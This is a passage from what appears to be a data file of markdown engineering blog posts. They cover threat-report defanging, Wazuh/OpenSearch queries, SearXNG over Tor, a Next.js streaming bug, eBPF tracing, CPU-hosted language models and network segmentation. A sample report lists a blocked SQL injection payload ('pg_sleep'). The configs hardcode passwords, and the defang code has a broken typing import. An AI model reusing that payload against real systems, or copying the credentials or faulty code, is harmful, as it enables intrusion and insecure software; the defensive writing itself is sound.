2. **Enrich**: Maps offensive IPs to GeoIP country codes and autonomous system numbers (ASNs).
3. **Defang**: Safely rewrites all IP addresses, domains, and URI strings.
4. **Publish**: Distributes the formatted executive report to our team portal and internal blog.

---

## 3. High-Performance Defanging Implementation (Python)

```python
import re
from typing import str

def defang_ip(ip: str) -> str:
    \\"\\"\\"
    Converts IPv4 and IPv6 addresses into safe, non-clickable strings.
    Example: 192.0.2.1 -> 192[.]0[.]2[.]1
             2001:db8::1 -> 2001[:]db8[:]::1
    \\"\\"\\"
    # IPv4 defanging
    if re.match(r"^(\\d{1,3}\\.){3}\\d{1,3}$", ip):
        return ip.replace(".", "[.]")
    # IPv6 defanging
    if ":" in ip:
        return ip.replace(":", "[:]")
    return ip

def defang_url(url: str) -> str:
    \\"\\"\\"
    Converts URLs to safe defanged strings:
    http:// -> hxxp://
    https:// -> hxxps://
    example.com -> example[.]com
    \\"\\"\\"
    url = re.sub(r"^http://", "hxxp://", url, flags=re.IGNORECASE)
    url = re.sub(r"^https://", "hxxps://", url, flags=re.IGNORECASE)
    return url.replace(".", "[.]")
```

---

## 4. Querying OpenSearch for 24-Hour Attacker Histograms

```python
from opensearchpy import OpenSearch
from datetime import datetime, timedelta

client = OpenSearch(
    hosts=[{"host": "opensearch.security.svc.cluster.local", "port": 9200}],
    http_auth=("admin", "SuperSecurePassword123!"),
    use_ssl=True,
    verify_certs=True,
    ca_certs="/etc/ssl/certs/ca-certificates.crt"
)

query = {
    "size": 0,
    "query": {
        "bool": {
            "must": [
                {"range": {"timestamp": {"gte": "now-24h"}}},
                {"terms": {"rule.id": ["100100", "100200", "100501"]}} # WAF/IPS drop rules
            ]
        }
    },
    "aggs": {
        "top_attackers": {
            "terms": {
                "field": "data.srcip.keyword",
                "size": 10
            },
            "aggs": {
                "top_rules": {
                    "terms": {"field": "rule.description.keyword", "size": 3}
                }
            }
        }
    }
}

response = client.search(body=query, index="wazuh-alerts-4.x-*")
```

---

## 5. Sample Output: Executive Threat Report

```markdown
# Daily Infrastructure Threat Intelligence Report: 2026-10-18

### Executive Summary
Over the past 24 hours, our edge perimeter intercepted and mitigated **14,289 malicious transactions**. Zero attacks penetrated the internal application boundary.

### Top Offensive IP Addresses (Defanged)
| Rank | Defanged Attacker IP | Country | Block Count | Primary Attack Vector |
| :--- | :--- | :--- | :--- | :--- |
| 1 | `198[.]51[.]100[.]42` | DE | 4,210 | OWASP CRS 942100 (SQLi) |
| 2 | `203[.]0[.]113[.]19` | US | 3,120 | Remote Code Execution probe |
| 3 | `192[.]0[.]2[.]88` | NL | 2,450 | Automated WordPress scanner |

### Sample Blocked Request Payloads:
- `hxxp://blog-stg[.]lab[.]internal/wp-admin/setup-config[.]php`
- `SELECT pg_sleep(10)--`
```

### Key Operational Benefits
1. Eliminates accidental outbound queries from security staff analyzing incident tickets.
2. Provides clean, automated daily executive visibility without manual analyst effort.
3. Fully compliant with security information sharing standards (STIX/TAXII).
"""
    },

    "searxng-tor-socks5-onion-search-integration": {
        "title": "Private OSINT: SearXNG with Tor SOCKS5h Routing",
        "excerpt": "Privacy-preserving OSINT architecture: deploying SearXNG with Tor SOCKS5h remote DNS resolution and Cilium zero-trust egress network policies on k3s.",
        "markdown": """## 1. Motivation: Private Threat Intelligence Gathering

Cyber threat intelligence (CTI) analysts frequently investigate emerging threat actor infrastructure, leaked credentials, and malware command-and-control (C2) domains. Conducting these inquiries via commercial search engines (Google, Bing, Yandex) exposes organizational IP addresses and search queries to ad trackers, commercial data brokers, and potentially the threat actors themselves.

To establish an air-gapped, privacy-preserving research workbench, we deployed a self-hosted **SearXNG** meta-search engine integrated with a dedicated **Tor daemon** running inside our Kubernetes cluster.

```
[Analyst Browser]
       │ (HTTPS)
       ▼
[SearXNG Engine (ClusterIP)]
       │
       ├── Public Queries (Direct or via Proxy)
       └── Onion Queries (*.onion)
             │ (SOCKS5h with Remote DNS)
             ▼
       [Tor Daemon Service: port 9050]
             │ (Tor Onion Routing Mesh)
             ▼
       [Hidden Services & Darknet Search Engines]
```

---

![Private OSINT: SearXNG with Tor SOCKS5h Routing Architecture Diagram](/_emdash/api/media/file/diag-searxng-tor-socks5-onion-search-integration.png)

## 2. The Critical Distinction: SOCKS5 vs SOCKS5h

When routing traffic through Tor, the single most dangerous failure mode is a **DNS Leak**.

- **Standard SOCKS5 (`socks5://`)**: The client application resolves domain names locally via cluster DNS (`kube-dns`), and only sends the resulting IP address through the proxy. Because `.onion` domains cannot be resolved by standard public DNS servers, local resolution fails, leaks the query to your ISP/upstream DNS, and returns `NXDOMAIN`.
- **SOCKS5h with Remote DNS (`socks5h://`)**: The `h` flag instructs the client to pass the raw hostname to the Tor proxy itself. The Tor daemon performs the name resolution inside the Tor circuit, guaranteeing **100% DNS leak protection** and enabling seamless `.onion` resolution!

---

## 3. SearXNG Configuration (`settings.yml`)

We configured SearXNG to activate darknet search engines (Ahmia, Torch) and proxy all onion traffic through our Tor service:

```yaml
use_default_settings: true
general:
  debug: false
  instance_name: "Lab OSINT Search"

search:
  safe_search: 0
  autocomplete: "duckduckgo"

outgoing:
  request_timeout: 10.0
  max_request_timeout: 15.0
  # Route all outgoing engine queries through Tor daemon
  proxies:
    all:
      - socks5h://tor.tor-proxy.svc.cluster.local:9050

engines:
  - name: ahmia
    engine: xpath
    paging: true
    search_url: http://juhanurmih5wgahdsspcxvalaysav4uzcrflgpamgahgtfa4a4mm6fqd.onion/search/?q={query}
    url_xpath: '//li[@class="result"]//cite'
    title_xpath: '//li[@class="result"]//h4'
    content_xpath: '//li[@class="result"]//p'
    categories: general
    disabled: false
    weight: 2.0
```

---

## 4. Hardened Tor Client Deployment on Kubernetes

We deployed the Tor daemon as a minimal, unprivileged container:

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: tor-proxy
  namespace: tor-proxy
spec:
  replicas: 1
  selector:
    matchLabels:
      app: tor-proxy
  template:
    metadata:
      labels:
        app: tor-proxy
    spec:
      containers:
        - name: tor
          image: alpine/tor:latest
          args:
            - "-f"
            - "/etc/tor/torrc"
          ports:
            - containerPort: 9050
              name: socks5
          resources:
            requests:
              cpu: 100m
              memory: 128Mi
            limits:
              cpu: 500m
              memory: 512Mi
          volumeMounts:
            - name: tor-config
              mountPath: /etc/tor
      volumes:
        - name: tor-config
          configMap:
            name: tor-config
---
apiVersion: v1
kind: ConfigMap
metadata:
  name: tor-config
  namespace: tor-proxy
spec:
  data:
    torrc: |
      SocksPort 0.0.0.0:9050
      SafeLogging 1
      CircuitBuildTimeout 10
      KeepalivePeriod 60
      NewCircuitPeriod 30
      NumEntryGuards 3
```

---

## 5. Network Policy: Zero-Trust Egress Isolation

To guarantee that the SearXNG application pod can never bypass Tor and accidentally leak traffic directly to the public internet, we enforce a strict **CiliumNetworkPolicy**:

```yaml
apiVersion: "cilium.io/v2"
kind: CiliumNetworkPolicy
metadata:
  name: searxng-tor-egress-only
  namespace: osint
spec:
  endpointSelector:
    matchLabels:
      app: searxng
  egress:
    # 1. Allow internal DNS queries to kube-dns
    - toEndpoints:
        - matchLabels:
            k8s:io.kubernetes.pod.namespace: kube-system
            k8s-app: kube-dns
      toPorts:
        - ports:
            - port: "53"
              protocol: UDP
    # 2. Allow egress ONLY to Tor SOCKS5 proxy
    - toEndpoints:
        - matchLabels:
            k8s:io.kubernetes.pod.namespace: tor-proxy
            app: tor-proxy
      toPorts:
        - ports:
            - port: "9050"
              protocol: TCP
    # 3. All other public WAN egress is DENIED
```

---

## 6. Verification and Leak Testing

We verified the installation by querying Tor Project's check endpoint from inside the SearXNG container:

```bash
kubectl exec -it deployment/searxng -n osint -- curl --socks5-hostname tor.tor-proxy.svc.cluster.local:9050 https://check.torproject.org/api/ip
# Output:
# {"IsTor":true,"IP":"185.220.101.45"}

# Verify direct WAN egress is completely blocked by Cilium:
kubectl exec -it deployment/searxng -n osint -- curl --connect-timeout 3 http://1.1.1.1
# Output:
# curl: (28) Connection timed out after 3001 milliseconds
```
Total privacy, zero DNS leaks, and an indispensable intelligence asset for security research.
"""
    },

    "reverse-proxy-nextjs-stream-truncation-content-length-bug": {
        "title": "Fixing Truncated Next.js Streams Behind Traefik",
        "excerpt": "Debugging premature stream cuts in Next.js behind Traefik: string.length vs Buffer.byteLength UTF-8 mismatches and reverse proxy framing fixes.",
        "markdown": """## 1. Problem Manifestation: Random JSON Truncation

Following the deployment of a new Next.js 14 application utilizing React Server Components (RSC) and Server-Sent Events (SSE) behind our Traefik v3 reverse proxy, users began reporting sporadic, irreproducible rendering failures.

Inspecting browser developer tools revealed:
- `net::ERR_CONTENT_LENGTH_MISMATCH`
- `SyntaxError: Unexpected end of JSON input`
- Network requests completed with `HTTP 200 OK`, but the final 10 to 80 bytes of HTML or JSON bodies were brutally severed.

Crucially, **the bug never occurred during local development** (when running `next dev` and accessing `localhost:3000` directly), but occurred consistently in production when requests passed through Traefik!

---

![Fixing Truncated Next.js Streams Behind Traefik Architecture Diagram](/_emdash/api/media/file/diag-reverse-proxy-nextjs-stream-truncation-content-length-bug.png)

## 2. Phase 1: Investigating Traefik Reverse Proxy Buffering

Our initial suspicion centered on Traefik's reverse proxy buffering and HTTP/2 multiplexing.

When a client establishes an HTTP/2 connection to Traefik, Traefik terminates the TLS connection and forwards requests to the upstream Next.js container over HTTP/1.1.
We examined Traefik's access logs:
```log
10.42.1.1 - - [18/Oct/2026:11:42:01 +0000] "GET /api/posts/summary HTTP/2.0" 200 4096 "-" "Mozilla/5.0..." 12ms
```
Traefik reported sending 4,096 bytes. However, when we checked the response body received by curl:
```bash
curl -i https://blog-stg.example.internal/api/posts/summary
# ... {"title": "【奥多摩】御岳山〜日の出山 縦走ハイク", "excerpt": "青梅線・古里駅から静かな大塚山を経て武蔵御嶽神社へ。日の出山か
# (Connection closed prematurely)
```
The response cut off mid-sentence!

---

## 3. Phase 2: The JavaScript String.length vs Buffer.byteLength Bug

We dived into the custom API route handler in Next.js that returned structured editorial data:

```typescript
// THE FATAL BUG IN THE NEXT.JS ROUTE HANDLER
export async function GET(request: Request) {
  const data = await getEditorialContent();
  const jsonString = JSON.stringify(data);

  return new Response(jsonString, {
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      // CRITICAL BUG HERE:
      "Content-Length": jsonString.length.toString(),
    },
  });
}
```

### The Root Cause: Characters vs Bytes!
In JavaScript:
- `String.prototype.length` returns the number of **UTF-16 code units** (characters).
- The HTTP `Content-Length` header **MUST specify the number of OCTETS (bytes)**, not characters!

When strings contain only ASCII characters (`A-Z`, `0-9`), 1 character equals exactly 1 byte.
However, when strings contain **multi-byte UTF-8 characters**—such as Japanese Kanji/Hiragana (3 bytes per character) or emojis (4 bytes per character):

```javascript
const str = "御岳山";
console.log(str.length); // 3 (characters)
console.log(Buffer.byteLength(str, "utf-8")); // 9 (bytes!)
```

### Why the Bug Only Manifested Behind Traefik:
1. **Direct to Node.js (`localhost:3000`)**: The Node.js development server buffered the stream and flushed the socket without strictly enforcing the mismatched `Content-Length`.
2. **Behind Traefik**: Traefik is an RFC-compliant reverse proxy written in Go. Go's `httputil.ReverseProxy` reads from the upstream socket **strictly up to the advertised `Content-Length`** bytes. 
3. Once Traefik had read `jsonString.length` bytes, it closed the upstream connection and transmitted the truncated chunk to the client, severing the remaining UTF-8 bytes and breaking the JSON payload!

---

## 4. The Resolution

### Fix 1: Eliminate Explicit Content-Length for Streaming & Dynamic Payloads
In modern HTTP/1.1 and HTTP/2, explicit `Content-Length` headers are completely unnecessary for dynamic responses. When omitted, frameworks use `Transfer-Encoding: chunked` or HTTP/2 DATA frame streaming automatically:

```typescript
// IDIOMATIC SOLUTION: Let the runtime manage framing
export async function GET(request: Request) {
  const data = await getEditorialContent();
  return Response.json(data); // Next.js Response.json handles framing natively
}
```

### Fix 2: If Fixed Length is Required, Use `Buffer.byteLength`
If a specific protocol or CDN caching tier mandates `Content-Length`:
```typescript
const jsonString = JSON.stringify(data);
const byteLength = Buffer.byteLength(jsonString, "utf-8");

return new Response(jsonString, {
  headers: {
    "Content-Type": "application/json; charset=utf-8",
    "Content-Length": byteLength.toString(),
  },
});
```

---

## 5. Verification & Unit Test Guardrails

We added an automated unit test suite asserting response stream completion across multi-byte UTF-8 strings:

```typescript
describe("API Streaming & Framing", () => {
  it("preserves complete Japanese multi-byte UTF-8 payloads", async () => {
    const res = await fetch("https://blog-stg.example.internal/api/posts/summary");
    expect(res.status).toBe(200);
    const body = await res.text();
    // Validate JSON completes without syntax error
    expect(() => JSON.parse(body)).not.toThrow();
  });
});
```

Payload truncation errors dropped to zero across all endpoints.
"""
    },

    "grafana-tempo-ebpf-obi-distributed-tracing": {
        "title": "Zero-Code Tracing: Grafana Tempo & eBPF OBI",
        "excerpt": "Zero-code distributed tracing on Kubernetes: capturing kernel syscalls with OpenTelemetry eBPF (OBI) and correlating Grafana Tempo traces with Loki.",
        "markdown": """## 1. The Dilemma of Microservice Observability

In modern cloud-native architectures comprising dozens of microservices written in different languages (Go, Node.js, Python, Rust), implementing distributed tracing has historically required extensive engineering toil:
- Manually importing OpenTelemetry SDKs into every codebase.
- Refactoring HTTP clients to propagate W3C trace context headers (`traceparent`).
- Maintaining SDK version compatibility across disparate runtime environments.

For legacy services, closed-source third-party binaries, or rapid prototyping environments, manual instrumentation is often cost-prohibitive.

To overcome this, we implemented **Zero-Code Distributed Tracing** by combining **OpenTelemetry eBPF Auto-Instrumentation (OBI / Grafana Beyla)** with **Grafana Tempo** and **MinIO** object storage.

```
[Linux Kernel (eBPF Hooks: kprobes / uprobes)]
       │ (Captures HTTP / gRPC / DB Syscalls)
       ▼
[OpenTelemetry eBPF Instrumentation (OBI)]
       │ (OTLP / gRPC)
       ▼
[OpenTelemetry Collector]
       │ (Batched OTLP Traces)
       ▼
[Grafana Tempo (Trace Store)] ──> [MinIO S3 Buckets]
       ▲
       │ (TraceQL Queries)
[Grafana Dashboards & Logs Correlation]
```

---

![Zero-Code Tracing: Grafana Tempo & eBPF OBI Architecture Diagram](/_emdash/api/media/file/diag-grafana-tempo-ebpf-obi-distributed-tracing.png)

## 2. How eBPF Captures Distributed Traces at the Kernel Layer

Extended Berkeley Packet Filter (eBPF) allows sandboxed programs to execute inside the Linux kernel in response to system events.

OBI (OpenTelemetry eBPF Auto-Instrumentation) attaches to:
1. **uprobes (Userspace Probes)** on Go/OpenSSL binaries to intercept HTTP/2 and TLS handshakes before encryption.
2. **kprobes (Kernel Probes)** on socket system calls (`sys_enter_connect`, `sys_enter_accept`, `sys_enter_writev`) to track request timings, status codes, and network latency.

When a service receives an HTTP request:
- OBI inspects incoming socket buffers for `traceparent` headers.
- If none exist, OBI generates a new root `TraceID` and `SpanID`.
- When the service makes downstream calls, OBI injects the `traceparent` header into outgoing socket buffers at the kernel layer, **completely transparently to the application code!**

---

## 3. Deploying OBI DaemonSet on Kubernetes

OBI runs as a lightweight DaemonSet with privileged kernel capabilities:

```yaml
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: otel-ebpf-instrumentation
  namespace: observability
spec:
  selector:
    matchLabels:
      app: otel-ebpf
  template:
    metadata:
      labels:
        app: otel-ebpf
    spec:
      hostPID: true # Required to inspect process namespaces
      containers:
        - name: obi
          image: otel/ebpf-instrumentation:latest
          securityContext:
            privileged: true
          env:
            - name: BPF_BATCH_TIMEOUT
              value: "50ms"
            - name: OTEL_EXPORTER_OTLP_ENDPOINT
              value: "http://otel-collector.observability.svc.cluster.local:4317"
            - name: OBI_KUBE_METADATA_ENABLE
              value: "true"
          resources:
            requests:
              cpu: 50m
              memory: 128Mi
            limits:
              cpu: 500m
              memory: 512Mi
```

---

## 4. Grafana Tempo Storage Architecture

Grafana Tempo provides massively scalable trace storage without requiring expensive indices (like Elasticsearch). It stores raw trace blocks directly in MinIO S3 object storage:

```yaml
# tempo-config.yaml
server:
  http_listen_port: 3200

distributor:
  receivers:
    otlp:
      protocols:
        grpc:
          endpoint: "0.0.0.0:4317"

storage:
  trace:
    backend: s3
    s3:
      bucket: tempo-traces
      endpoint: minio.storage.svc.cluster.local:9000
      access_key: minioadmin
      secret_key: miniosecret
      insecure: true
    wal:
      path: /var/tempo/wal
```

---

## 5. Correlating Traces with Grafana Loki Logs

The true power of this architecture emerges when connecting logs and traces in Grafana. By configuring derived fields in Grafana Loki:

```yaml
# Loki datasource config in Grafana
derivedFields:
  - matcherRegex: "trace_id=([a-f0-9]+)"
    name: TraceID
    url: "$${__trace.id}"
    datasourceUid: tempo-datasource
```
When viewing an error log line in Loki, an interactive button **"View Trace in Tempo"** appears instantly. Clicking it displays the complete distributed waterfall trace, showing the precise downstream service, database query, or network timeout responsible for the error.

---

## 6. Benchmarking Resource Overhead

We evaluated cluster performance under 5,000 requests per second with and without eBPF tracing:
- CPU overhead on worker nodes: **+1.2% vCPU**
- Memory footprint per node: **~140 MiB**
- Additional latency introduced: **< 0.15ms per span**

Zero code changes, zero SDK maintenance, and complete full-stack observability.
"""
    },

    "k3s-cpu-slm-deepseek-vs-qwen25-gemini-flash-lite-cost-balance": {
        "title": "Self-Hosting SLMs on CPU-Only k3s with Qwen2.5",
        "excerpt": "Operating CPU-only SLMs on k3s: why DeepSeek-R1 fails in CPU pipelines, Qwen2.5-3B benchmarks, and LiteLLM dynamic hybrid routing with Gemini Flash-Lite.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["development"],
            "tag": ["kubernetes", "ai", "tools"]
        },
        "markdown": """## 1. System Architecture & CPU Compute Constraints

Running local LLM inference on CPU introduces hard physical constraints that do not exist on unified memory systems or GPU clusters. In autoregressive token generation, the computational bottleneck is not raw FLOPS, but **memory bandwidth**: every generated token requires transferring the entire active parameter weight matrix across the CPU memory bus.

To achieve acceptable interactive throughput (`>= 20 tokens/sec`) on standard multi-core server CPUs (AMD EPYC / Ryzen or Intel Xeon) without starving other containerized workloads, we established the following architectural constraints:

- **Parameter Boundary**: Models must be strictly capped between `1.0B` and `3.8B` parameters. Models exceeding `7B` parameters saturate DDR4/DDR5 channels, dropping throughput to unusable sub-10 token/sec levels on CPU.
- **Quantization Standard**: 4-bit Medium Quantization (`Q4_K_M` via GGUF) is enforced, preserving 98%+ of perplexity benchmarks while reducing the memory footprint to `1.8 GiB – 2.6 GiB` per instance.
- **Context Length Clamping**: Strict limits of `1,024` to `2,048` tokens are applied. Because self-attention complexity scales quadratically ($O(N^2)$) with context length, unconstrained context buffers quickly trigger RAM starvation and CPU cache eviction storms.
- **Container Runtime**: Ollama deployed as a lightweight Kubernetes `Deployment` inside namespace `ai`, paired with a **LiteLLM** proxy gateway that provides OpenAI-compatible routing, fallback management, and distributed rate limiting.

---

![Self-Hosting SLMs on CPU-Only k3s with Qwen2.5 Architecture Diagram](/_emdash/api/media/file/diag-k3s-cpu-slm-deepseek-vs-qwen25-gemini-flash-lite-cost-balance.png)

## 2. The DeepSeek Dilemma: Why Reasoning Models Fail in CPU Pipelines

During our initial investigation, the DeepSeek architecture was heavily evaluated due to its state-of-the-art benchmark results. However, empirical testing revealed critical blockers across both the flagship architecture and its distilled variants:

1. **Flagship DeepSeek-V3 / R1 (671B MoE)**: Operating the full 671-billion parameter Mixture-of-Experts architecture requires in excess of `350 GiB` of RAM even under aggressive 4-bit quantization. On CPU, inference speed degraded to less than `0.7 tokens/sec`, rendering synchronous API consumption entirely infeasible.
2. **Distilled Reasoning Models (`DeepSeek-R1-Distill-Qwen-1.5B` / `7B`)**: The smaller distilled models execute comfortably within memory limits on CPU. However, their core architectural characteristic—the mandatory generation of extensive *Chain of Thought* reasoning tokens enclosed in `<think>` tags—creates severe operational friction:
   - **Latency Explosion**: For a deterministic task requiring a simple 5-word output or a boolean JSON payload, DeepSeek-R1 regularly produces between `400` and `1,200` tokens of internal contemplation. On a CPU delivering `~15 tokens/sec`, this adds **30 to 80 seconds of queuing delay** per transaction, completely stalling real-time event processing.
   - **Structural Output Corruption**: When integrated into automated workflows expecting rigid JSON payloads (e.g., Pydantic parsers or Kubernetes admission controllers), the verbose reasoning text frequently leaks into the output or terminates before closing delimiters, resulting in high parser error rates and requiring brittle regex sanitizers.

> **Conclusion**: Reasoning models are designed for complex human-facing brainstorming and multi-step mathematical proofs; they are fundamentally misaligned with deterministic, high-throughput machine-to-machine data extraction on CPU.

---

## 3. Selection & Benchmarking: Why Qwen2.5-3B-Instruct Wins

After eliminating reasoning-first models, we subjected standard instruction-tuned SLMs to rigorous evaluation, focusing on `Qwen2.5` (1.5B and 3B), `Llama-3.2` (1B and 3B), and `Phi-3.5-mini`. **`Qwen2.5-3B-Instruct`** emerged as the undisputed winner across all primary operational metrics:

| Model (`Q4_K_M`) | Memory Footprint | Sustained CPU Throughput | TTFT (8 vCPU) | Task Completion (JSON Extraction) |
| :--- | :--- | :--- | :--- | :--- |
| `Qwen2.5-1.5B-Instruct` | 1.45 GiB | **41.8 tokens/sec** | 210 ms | **1.15 sec** (0 thinking tokens) |
| `Qwen2.5-3B-Instruct` | 2.15 GiB | **27.4 tokens/sec** | 340 ms | **1.80 sec** (99.4% schema pass) |
| `DeepSeek-R1-Distill-1.5B` | 1.50 GiB | 16.2 tokens/sec | 390 ms | **38.20 sec** (~620 `<think>` tokens) |

- **Zero-Preamble Instant Response**: Unlike R1, Qwen2.5 begins outputting the target JSON structure on token index `#0` without conversational filler or reasoning tangents. Time-to-First-Token (TTFT) on an 8-vCPU container remained consistently under `350ms`.
- **Strict Schema Adherence**: Qwen2.5 demonstrated exceptional compliance with multi-field JSON schemas, regex constraints, and structured key-value extractions, achieving a **99.4% first-pass parsing success rate** in automated log analysis tests.

---

## 4. FinOps Strategy: The Hybrid SLM + Gemini Flash-Lite Architecture

Deploying a self-hosted model should never be treated as an all-or-nothing proposition. In fact, attempting to force a 3B SLM to execute long-context synthesis or multi-document comparative analysis leads to severe hallucinations and degraded accuracy.

The optimal enterprise FinOps strategy is a **tiered hybrid architecture** orchestrated through LiteLLM:

### Tier 1: Local In-Cluster SLM (`Qwen2.5-3B` on k3s)
- **Workloads**: Real-time SIEM log categorization (Wazuh `444` blocks), payload tokenization, internal routing decisions, PII masking, and local health probes.
- **Economics**: `$0.00` incremental token cost. 100% data residency within private network boundaries (zero egress bandwidth costs, zero risk of data leakage to external vendors).
- **Throughput**: Handles **80% to 90%** of total daily transaction volume.

### Tier 2: Cloud Frontier Utility (Google Gemini 2.5 Flash & Flash-Lite)
- **Workloads**: Cross-correlating multi-source threat intelligence feeds, summarizing multi-thousand-line stack traces, weekly platform executive reports, and fallback processing when local queues exceed concurrency thresholds.
- **Economics**: Priced at approximately `$0.075` to `$0.15` per million tokens, Gemini Flash-Lite is cheap enough that offloading complex, low-frequency tasks costs mere pennies per month while delivering world-class 1M+ token context capabilities.

---

## 5. Production Deployment Specification

The local inferencing stack is codified in GitOps via Helm and deployed into the `ai` namespace. Below is the production resource and concurrency profile:

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: ollama-slm
  namespace: ai
spec:
  replicas: 1
  template:
    spec:
      containers:
        - name: ollama
          image: ollama/ollama:latest
          env:
            - name: OLLAMA_NUM_PARALLEL
              value: "2"
            - name: OLLAMA_KEEP_ALIVE
              value: "24h"
          resources:
            requests:
              cpu: "1000m"
              memory: "2Gi"
            limits:
              cpu: "4000m"
              memory: "4Gi"
```

- **Fallback Routing**: LiteLLM sits in front as an internal ClusterIP service (`litellm.ai.svc:4000`), presenting a standard OpenAI `/v1/chat/completions` endpoint. If the local Ollama instance experiences latency spikes (`> 4000ms` TTFT) or returns an error, the request automatically falls back to Gemini Flash-Lite, ensuring uninterrupted pipeline SLA.

---

## 6. Key Takeaways & Best Practices

1. **Never deploy reasoning-style models (`DeepSeek-R1` distillations) on CPU** for deterministic machine pipelines. The hidden latency of unconstrained thinking tokens destroys pipeline throughput.
2. **`Qwen2.5-3B-Instruct` is the gold standard** for lightweight, structured CPU inference, offering unmatched speed and schema adherence within a 2 GiB footprint.
3. **Combine local SLMs with hyperscale Lite frontier APIs (`Gemini Flash-Lite`)**: Offload high-volume routine tasks to local compute for data privacy and zero marginal cost, while reserving commercial APIs for complex reasoning and long-context synthesis.
"""
    },
    "why-authn-alone-loses-to-cve-fatigue-network-control-global-edge": {
        "title": "Why AuthN Alone Loses to CVE Fatigue at Edge",
        "excerpt": "Auth and RBAC alone leave admin endpoints exposed to CVEs. Separate global edges, mesh ACLs, and internal planes for calm, scheduled security updates.",
        "taxonomies": {
            "theme": ["engineering"],
            "category": ["security", "infrastructure"],
            "tag": ["security", "kubernetes", "waf"]
        },
        "markdown": """## 1. The Illusion of "AuthN/AuthZ-Only" Security

Modern web frameworks and Zero-Trust marketing often encourage a dangerously simple architecture: expose an application directly behind a single TLS load balancer, place an OIDC login screen or RBAC middleware in front of it, and assume the system is safe because "unauthenticated users get `401 Unauthorized`."

In production operations, **authentication and authorization alone guarantee an exhausting, never-ending race against CVEs**:

- **Pre-Authentication Attack Surface**: Every TLS parser, HTTP/2 frame decoder, reverse-proxy header parser, SSRF vector, path-normalization bug, and framework deserialization flaw executes *before* your session cookie or JWT is ever validated.
- **Exposed Admin & Management Planes**: When `/_admin`, `/api/config`, or `/metrics` live on the same public ingress listener as `/` and rely solely on an application login form, every vulnerability in the login UI, OAuth callback, or session store becomes an internet-wide critical incident.
- **Unbounded Blast Radius**: Without egress and east-west network controls, a single exploitable dependency in a public frontend container grants an attacker direct TCP reachability to databases, object storage, and internal APIs.

> **Core Thesis**: Application authentication (`AuthN`) and authorization (`AuthZ`) should act as the *inner lock* on a room, not the outer fence around the building. When you combine a **narrow Global Edge cross-section** with **zero-trust network control**, most critical framework CVEs lose network reachability—turning 2 AM emergency patching into calm, scheduled maintenance.

---

## 2. Three Orthogonal Planes: Global Edge, Network Mesh, and Application Auth

![Global Edge Cross-Section, Zero-Trust Network Control, and Application AuthN/AuthZ Architecture](/_emdash/api/media/file/diag-why-authn-alone-loses-to-cve-fatigue-network-control-global-edge.png)

Instead of asking a single application layer to defend against every threat, we separate security responsibilities across three orthogonal planes:

| Security Plane | Primary Mechanism | What It Eliminates | Operational Effect on CVEs |
| :--- | :--- | :--- | :--- |
| **1. Global Edge Cross-Section** | CDN edge (`CloudFront`) + Cloud Gateway + Edge Secret header | Volumetric floods, direct origin IP probing, public access to admin/API routes | Admin/control-plane CVEs become **unreachable (`403`/`404`)** from the public internet |
| **2. Zero-Trust Network Control** | Mesh ACLs (`WireGuard`/`Headscale`) + eBPF `CiliumNetworkPolicy` | Unauthorized lateral movement, pod-to-DB pivot, unapproved egress (`C2` / SSRF) | Even a compromised public pod cannot reach unrelated namespaces or metadata/DB ports |
| **3. Application AuthN/AuthZ & Triage** | Central `OIDC` IdP (`Keycloak`) + `Trivy` SBOM / `Wazuh` SIEM | Privilege escalation, unauthorized tenant actions, unpatched high-risk packages | Vulnerability triage shifts from panic patching to **reachability-aware SLAs** |

---

## 3. Having a Global Cross-Section: Shrinking What Faces the Internet

A **Global Edge Cross-Section** means the public internet never touches your Kubernetes cluster directly, and never sees your full application surface.

### 3.1 Edge-to-Origin Separation
1. **No Public Origin Exposure**: The cluster sits behind a private overlay mesh (`100.64.0.0/10`) with no home or datacenter ports exposed directly to `0.0.0.0/0`. Only a lightweight cloud edge gateway accepts ingress from the CDN.
2. **Origin-Verify Header**: Every request forwarded from the CDN carries a rotated shared secret header (e.g., `X-Edge-Secret`). Any direct request hitting the origin gateway without that header is dropped before reaching the Ingress controller.
3. **Path-Level Isolation at the Ingress Boundary**: Public hostnames (`example.com`) explicitly block administrative and internal API prefixes at the router (`Traefik IngressRoute`), while operator access uses separate internal-only hostnames (`app.example.internal`) reachable exclusively over the private mesh.

```yaml
# Example: Public host explicitly excludes admin & internal endpoints
apiVersion: traefik.io/v1alpha1
kind: IngressRoute
metadata:
  name: web-public-boundary
spec:
  entryPoints:
    - web
  routes:
    - match: Host(`example.com`) && !PathPrefix(`/_admin`) && !PathPrefix(`/api/internal`)
      kind: Rule
      priority: 20
      services:
        - name: web-app
          port: 80
```

Because `!PathPrefix('/_admin')` is enforced at the edge proxy rather than inside the application's router, **an authentication bypass bug in `/_admin` is no longer internet-exploitable**.

---

## 4. Network Control: Mesh ACLs and eBPF Default-Deny

If the Global Edge shrinks the *north-south* surface, **Network Control** locks down *east-west* and *egress* paths inside the infrastructure.

### 4.1 Overlay Mesh ACLs (Who Can Reach Whom)
Using a WireGuard-based control plane (`Headscale`), nodes are grouped by trust role rather than flat subnet trust:
- **Edge Gateway (`tag:edge`)**: Allowed to forward HTTP/HTTPS *only* to the Traefik ingress endpoint—never to SSH (`22`), Kubernetes API (`6443`), or database nodes.
- **Operator Devices (`group:ops`)**: Allowed to reach internal-only hostnames (`*.example.internal`) and management planes after device authentication.
- **Cluster Nodes (`tag:k8s`)**: Isolated to cluster mesh traffic and telemetry ingestion.

### 4.2 eBPF L3/L4 Micro-Segmentation (`CiliumNetworkPolicy`)
Inside Kubernetes, relying on a flat pod network means a single SSRF or RCE vulnerability in a public web pod exposes every ClusterIP service in the cluster. Enforcing `CiliumNetworkPolicy` with explicit allowlists eliminates that pivot:

```yaml
apiVersion: cilium.io/v2
kind: CiliumNetworkPolicy
metadata:
  name: cnp-web-app
  namespace: web-prod
spec:
  endpointSelector:
    matchLabels:
      app: web-app
  egress:
    - toEndpoints:
        - matchLabels:
            io.kubernetes.pod.namespace: kube-system
            k8s-app: kube-dns
      toPorts:
        - ports:
            - port: "53"
              protocol: UDP
    - toEndpoints:
        - matchLabels:
            cnpg.io/cluster: app-db
      toPorts:
        - ports:
            - port: "5432"
              protocol: TCP
    - toEndpoints:
        - matchLabels:
            io.kubernetes.pod.namespace: minio
            app: minio
      toPorts:
        - ports:
            - port: "9000"
              protocol: TCP
```

